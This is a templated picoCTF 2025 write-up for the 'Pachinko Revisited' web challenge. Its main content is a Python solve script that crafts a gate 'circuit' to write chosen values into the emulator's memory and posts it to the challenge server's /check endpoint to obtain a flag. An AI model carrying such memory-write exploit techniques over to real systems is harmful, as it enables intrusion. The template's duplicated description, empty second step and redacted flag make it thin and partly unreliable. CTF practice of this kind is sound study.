# Pachinko Revisited

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-33DB4CD69C3F0D6B`
> Repository: PS-003R32/picoCTF
> Original path: picoCTF-2025/Web-Exploitation/Pachinko Revisited.md
> Source: https://github.com/PS-003R32/picoCTF/blob/bcaf80b370d938d63f2b924f648d681ce5fd96da/picoCTF-2025/Web-Exploitation/Pachinko%20Revisited.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** picoCTF
**Difficulty:** 

## Description

We cannot help but be interested in the stories of people that history pushes aside so thoughtlessly. Find all artifacts and instance connections in Pachinko. Submit flag two here. You can read about the challenge here. Flag:

## Concept

We cannot help but be interested in the stories of people that history pushes aside so thoughtlessly. Find all artifacts and instance connections in Pachinko. Submit flag two here. You can read about the challenge here. Flag:

## Objective

Reproduce the documented solution for Pachinko Revisited and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2

## Tools

python

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```python
import requests

IN1, IN2, IN3, IN4 = range(5, 9)
OUT1, OUT2, OUT3, OUT4 = range(1, 5)

def con(a: int, b: int, o: int):
    return { "input1": a, "input2": b, "output": o }

def num(n: int, const: int, dest: int):
    r = []
    for b in f"{n:0b}"[1:]:
        r.append(con(dest, dest, dest))
        if b == "1":
            r.append(con(0 + const, dest, dest))
    return r

def write(base: int, addr: int, n: int):
    total = base - 4 + addr.bit_length() + addr.bit_count() + n.bit_length() + n.bit_count()
    total *= 3
    const = total + 3
    r = [
        *num(addr, 0x800 + const, 0x800 + total + 2),
        *num(n, 0x800 + const, 0x800 + const + 1),
        con(0xff0, 0x800 + const + 1, 1),
        con(1, 1, 1),
    ]
    return r

A = 0
B = A + 6
TARGET = A + 10 * 3

circ= [
    con(0xfff, 0xfff, 0xfff),
    con(0xfff, 0xfff, 0xfff),
    con(0x22, 0x101, 0x101),
    con(0x800 + A + 0, 0x800 + A + 1, 0x800 + TARGET + 2),
    con(0x800 + A + 2, 0x800 + A + 3, 0x800 + TARGET + 2),

    con(0x800 + A + 4, 0x800 + A + 5, 0x800 + TARGET + 2),
    con(0x800 + TARGET + 2, 0x800 + TARGET + 2, 0x800 + TARGET + 2),
    con(0x800 + B + 0, 0x800 + B + 0, 0x800 + B + 0),
    con(0x800 + TARGET + 2, 0x800 + B + 0, 0x800 + TARGET + 2),
    con(0x800 + B + 1, 0x800 + B + 1, 0x800 + B + 2),

    con(0x800 + B + 2, 0x800 + B + 2, 1),
]
circ.extend(write(len(circ), 0xf000 + 38, 0x0d))
circ.extend(write(len(circ), 0xf000 + 39, 0x6f73))
circ.extend(write(len(circ), 0xf000 + 40, 0x1d))
circ.extend(write(len(circ), 0xf000 + 41, 0x6563))
circ.extend(write(len(circ), 0xf000 + 42, 0x2d))
circ.extend(write(len(circ), 0xf000 + 43, 0x2e69))
circ.extend(write(len(circ), 0xf000 + 44, 0x3d))
circ.extend(write(len(circ), 0xf000 + 45, 0x6f00))
circ.extend(write(len(circ), 0xf000 + 46, 0x0e))
circ.extend(write(len(circ), 0xf000 + 47, 0x0f))

HOST = "http://activist-birds.picoctf.net:61075/"
res = requests.post(f"{HOST}/check", json={
    "circuit": circ
})
print(res.status_code)
print(res.text)
print(res.json())
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

**Expected:** <REDACTED_FLAG>

## Source

- Repository: `PS-003R32/picoCTF`
- Path: `picoCTF-2025/Web-Exploitation/Pachinko Revisited.md`
- Commit: `bcaf80b370d938d63f2b924f648d681ce5fd96da`
- URL: https://github.com/PS-003R32/picoCTF/blob/bcaf80b370d938d63f2b924f648d681ce5fd96da/picoCTF-2025/Web-Exploitation/Pachinko%20Revisited.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
